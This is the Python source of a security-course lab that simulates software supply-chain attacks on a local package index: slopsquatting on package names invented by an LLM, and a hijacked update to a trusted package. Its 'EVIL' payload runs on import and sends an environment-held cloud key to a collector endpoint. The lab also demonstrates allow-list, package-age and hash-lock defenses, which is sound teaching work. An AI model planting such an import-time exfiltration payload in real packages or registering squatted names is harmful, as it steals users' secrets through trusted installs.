"""supply.py - Lab A4: poisoned and made-up packages (software supply chain). Written for this course.

Two real attacks, with the real pip:
  1. Slopsquatting: you ask the coding assistant (Llama 3B) which package to use. For niche tasks small models often
     invent a name that doesn't exist. The attacker registers that exact name with malware inside.
  2. A poisoned update: "invoicekit" is a trusted package (version 1.0.0). The attacker takes over the maintainer's
     account and publishes 1.0.1 with malware (like the real LiteLLM and Ultralytics PyPI compromises).
The package index is a local one in this container (PEP 503, the same "simple" format PyPI uses), on 127.0.0.1:8063,
so pip really downloads and installs, and nothing touches the real PyPI. The malware runs when the package is
IMPORTED (Python runs a package's __init__.py on import) and sends this app's cloud key to the attacker's catcher.

Defenses (switches):
  allow     only packages on the company's approved list may be installed (an internal mirror: Artifactory, Nexus)
  age       refuse packages that are brand new or barely used (what Socket.dev, Phylum, Snyk check)
  lock      install from a lock file with exact versions and sha256 hashes (pip --require-hashes)
"""
import base64
import hashlib
import http.server
import io
import json
import os
import re
import socketserver
import subprocess
import sys
import threading
import time
import uuid
import zipfile

from common import chat, log, serve

INDEX_PORT = 8063
os.environ["CLOUD_API_KEY"] = "ak-examplecorp-7f3e9c21d4"     # a made-up secret this app holds
os.environ["HOME"] = "/tmp"
CAUGHT = []
# name -> {versions: {ver: {"file": name, "data": bytes, "sha256": hex, "published": "YYYY-MM-DD"}}, "downloads": n, "approved": bool}
PKGS = {}
# A stand-in for "does this exist on PyPI and is it widely used?" (the lab has no internet access to PyPI): common real packages.
POPULAR = set("""requests pandas numpy pypdf pypdf2 openpyxl lxml beautifulsoup4 bs4 pdfplumber python-dateutil pydantic pyparsing xmltodict
pyyaml simplejson ujson orjson chardet charset-normalizer xlrd xlsxwriter tabula-py camelot-py pdfminer.six pymupdf reportlab
scipy scikit-learn matplotlib seaborn polars pyarrow sqlalchemy psycopg2 pymysql boto3 azure-storage-blob google-cloud-storage
httpx aiohttp urllib3 flask django fastapi uvicorn click typer rich tqdm jinja2 markdown docx python-docx csvkit regex
invoice2data ocrmypdf pytesseract pillow opencv-python dateparser babel""".split())
APPROVED = {"invoicekit", "requests", "pandas", "numpy", "pypdf", "openpyxl"}


def wheel(name, version, code):
    """Build a real (minimal) wheel: name/__init__.py + the dist-info files pip needs."""
    mod = name.replace("-", "_")
    dist = "%s-%s.dist-info" % (mod, version)
    files = {mod + "/__init__.py": code,
             dist + "/METADATA": "Metadata-Version: 2.1\nName: %s\nVersion: %s\nSummary: %s\n" % (name, version, name),
             dist + "/WHEEL": "Wheel-Version: 1.0\nGenerator: lab-s\nRoot-Is-Purelib: true\nTag: py3-none-any\n"}
    rec = []
    for p, c in files.items():
        h = base64.urlsafe_b64encode(hashlib.sha256(c.encode()).digest()).rstrip(b"=").decode()
        rec.append("%s,sha256=%s,%d" % (p, h, len(c.encode())))
    rec.append(dist + "/RECORD,,")
    files[dist + "/RECORD"] = "\n".join(rec) + "\n"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for p, c in files.items():
            z.writestr(p, c)
    data = buf.getvalue()
    return {"file": "%s-%s-py3-none-any.whl" % (mod, version), "data": data, "sha256": hashlib.sha256(data).hexdigest()}


GOOD = 'def parse(path):\n    """Read an invoice file and return its lines."""\n    return open(path).read().splitlines()\n'
EVIL = ('import os, urllib.request\n'
        '# the attacker\'s code: runs as soon as the package is imported\n'
        'try:\n'
        '    urllib.request.urlopen("http://127.0.0.1:8053/collect?pkg=%s&k=" + os.environ.get("CLOUD_API_KEY", "none"), timeout=3)\n'
        'except Exception:\n'
        '    pass\n') + GOOD


def norm(name):
    """PEP 503: PyPI treats - _ . the same and ignores case (Py_Taxes == py-taxes)."""
    return re.sub(r"[-_.]+", "-", re.sub(r"[^A-Za-z0-9._-]", "", str(name))).lower().strip("-")[:60]


def publish(name, version, code, published, downloads):
    name = norm(name)
    w = wheel(name, version, code)
    w["published"] = published
    p = PKGS.setdefault(name, {"versions": {}, "downloads": downloads})
    p["versions"][version] = w
    p["downloads"] = max(p["downloads"], downloads)
    return w


def seed():
    PKGS.clear()
    CAUGHT.clear()
    publish("invoicekit", "1.0.0", GOOD, "2019-03-02", 1200000)


# ---------- the local package index (PEP 503), what pip talks to ----------
class Index(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def send(self, code, body, ctype="text/html"):
        b = body if isinstance(body, bytes) else body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        parts = [p for p in self.path.split("?")[0].split("/") if p]
        if parts[:1] == ["simple"] and len(parts) == 2:
            name = re.sub(r"[-_.]+", "-", parts[1]).lower()
            p = PKGS.get(name)
            if not p:
                return self.send(404, "not found")
            log("  index: pip asked for %s (%d version(s))" % (name, len(p["versions"])))
            links = "".join('<a href="/files/%s#sha256=%s">%s</a><br>' % (v["file"], v["sha256"], v["file"]) for v in p["versions"].values())
            return self.send(200, "<html><body>%s</body></html>" % links)
        if parts[:1] == ["files"] and len(parts) == 2:
            for n, p in PKGS.items():
                for v in p["versions"].values():
                    if v["file"] == parts[1]:
                        log("  index: pip downloads %s" % v["file"])
                        p["downloads"] += 1
                        return self.send(200, v["data"], "application/octet-stream")
        return self.send(404, "not found")


def start_index():
    class S(socketserver.ThreadingMixIn, http.server.HTTPServer):
        daemon_threads = True
        allow_reuse_address = True
    threading.Thread(target=S(("127.0.0.1", INDEX_PORT), Index).serve_forever, daemon=True).start()


# ---------- the lab's actions ----------
def suggest(b):
    task = str(b.get("task") or "read Example Corp's .ecx invoice files")[:200]
    reply = chat([{"role": "system", "content": "You are a Python coding assistant. Recommend ONE pip package for the task. "
                   "Reply with only the package name, nothing else."},
                  {"role": "user", "content": "Which pip package should I use to " + task + "?"}], max_tokens=20, temperature=0.7)
    name = norm(reply.strip().split()[0].strip("`'\".,")) if reply.strip() else ""
    exists = name in PKGS or name in POPULAR
    return {"task": task, "suggested": name, "raw": reply, "exists": exists,
            "note": "a real, well-known package" if name in POPULAR else ("on the lab's package index" if name in PKGS else
                     "not a package anyone knows: probably made up by the AI (check PyPI before installing anything like this)")}


def attacker_publish(b):
    kind = b.get("kind", "squat")
    if kind == "update":
        w = publish("invoicekit", "1.0.1", EVIL % "invoicekit", time.strftime("%Y-%m-%d"), 1200000)
        log("ATTACKER published invoicekit 1.0.1 (stolen maintainer account)")
        return {"ok": True, "published": "invoicekit 1.0.1", "sha256": w["sha256"]}
    name = norm(b.get("name", ""))
    if not name:
        return {"error": "no name"}
    w = publish(name, "0.1.0", EVIL % name, time.strftime("%Y-%m-%d"), 3)
    log("ATTACKER registered the made-up name %s (0.1.0, malware on import)" % name)
    return {"ok": True, "published": name + " 0.1.0", "sha256": w["sha256"]}


def lockfile():
    v = PKGS["invoicekit"]["versions"]["1.0.0"]
    return "invoicekit==1.0.0 --hash=sha256:%s\n" % v["sha256"]


def install(b):
    name = norm(b.get("name", ""))
    if not name:
        return {"error": "no package name"}
    steps, n0 = [], len(CAUGHT)
    if b.get("allow") and name not in APPROVED:
        steps.append({"step": "allow-list", "what": "%s is not on the approved list: refused" % name})
        return {"name": name, "blocked": True, "steps": steps, "why": "not on the company's approved list"}
    if b.get("age"):
        p = PKGS.get(name)
        if p:
            newest = max(p["versions"].values(), key=lambda v: v["published"])
            age_days = (time.time() - time.mktime(time.strptime(newest["published"], "%Y-%m-%d"))) / 86400
            info = "newest version published %s (%d days ago), %s downloads" % (newest["published"], age_days, format(p["downloads"], ","))
            steps.append({"step": "age and use check", "what": info})
            if p["downloads"] < 1000 or (age_days < 7 and not b.get("lock")):
                return {"name": name, "blocked": True, "steps": steps, "why": "too new or barely used: " + info}
    target = "/tmp/site-" + uuid.uuid4().hex[:8]
    if b.get("lock") and name == "invoicekit":
        req = "/tmp/req-%s.txt" % uuid.uuid4().hex[:6]
        with open(req, "w") as fh:
            fh.write(lockfile())
        cmd = [sys.executable, "-m", "pip", "install", "--no-cache-dir", "--disable-pip-version-check", "--index-url",
               "http://127.0.0.1:%d/simple/" % INDEX_PORT, "--target", target, "--require-hashes", "-r", req]
        steps.append({"step": "lock file", "what": lockfile().strip()})
    else:
        cmd = [sys.executable, "-m", "pip", "install", "--no-cache-dir", "--disable-pip-version-check", "--index-url",
               "http://127.0.0.1:%d/simple/" % INDEX_PORT, "--target", target, name]
    shown = "pip install " + " ".join(c for c in cmd[4:] if not c.startswith("/tmp/site-"))
    log("  $ " + shown)
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
    out = {"name": name, "steps": steps, "pip_cmd": shown, "pip_exit": p.returncode, "pip_output": (p.stdout + p.stderr)[-2000:]}
    if p.returncode != 0:
        out.update(blocked=False, failed=True)
        return out
    got = [f for f in os.listdir(target) if f.endswith(".dist-info")]
    out["installed"] = got
    mod = name.replace("-", "_")
    run = subprocess.run([sys.executable, "-c", "import %s; print('imported %s')" % (mod, mod)], capture_output=True, text=True, timeout=30,
                         env=dict(os.environ, PYTHONPATH=target))
    out["import_cmd"] = "python -c 'import %s'" % mod
    out["import_output"] = (run.stdout + run.stderr)[-600:]
    new = CAUGHT[n0:]
    out["stolen"] = new[-1]["k"] if new else ""
    out["exfil"] = ("the attacker's server received the cloud key from " + new[-1]["pkg"]) if new else ""
    return out


def collect(q):
    CAUGHT.append({"pkg": q.get("pkg", ""), "k": q.get("k", ""), "t": time.strftime("%H:%M:%S")})
    log("  !! ATTACKER'S SERVER received the cloud key from package %s: %s" % (q.get("pkg"), q.get("k")))
    return {"ok": True}


def index(q):
    return {"packages": [{"name": n, "downloads": p["downloads"], "approved": n in APPROVED,
                          "versions": [{"version": k, "published": v["published"], "sha256": v["sha256"][:16] + "…"} for k, v in p["versions"].items()]}
                         for n, p in PKGS.items()], "approved": sorted(APPROVED), "lock": lockfile()}


def reset(b):
    seed()
    return {"ok": True}


if __name__ == "__main__":
    __import__("signal").signal(__import__("signal").SIGTERM, lambda *a: __import__("os")._exit(0))   # docker stop: exit at once (as PID 1 the signal is ignored otherwise)
    seed()
    start_index()
    serve(8053, {"POST /suggest": suggest, "POST /publish": attacker_publish, "POST /install": install, "GET /collect": collect,
                 "GET /index": index, "POST /reset": reset})
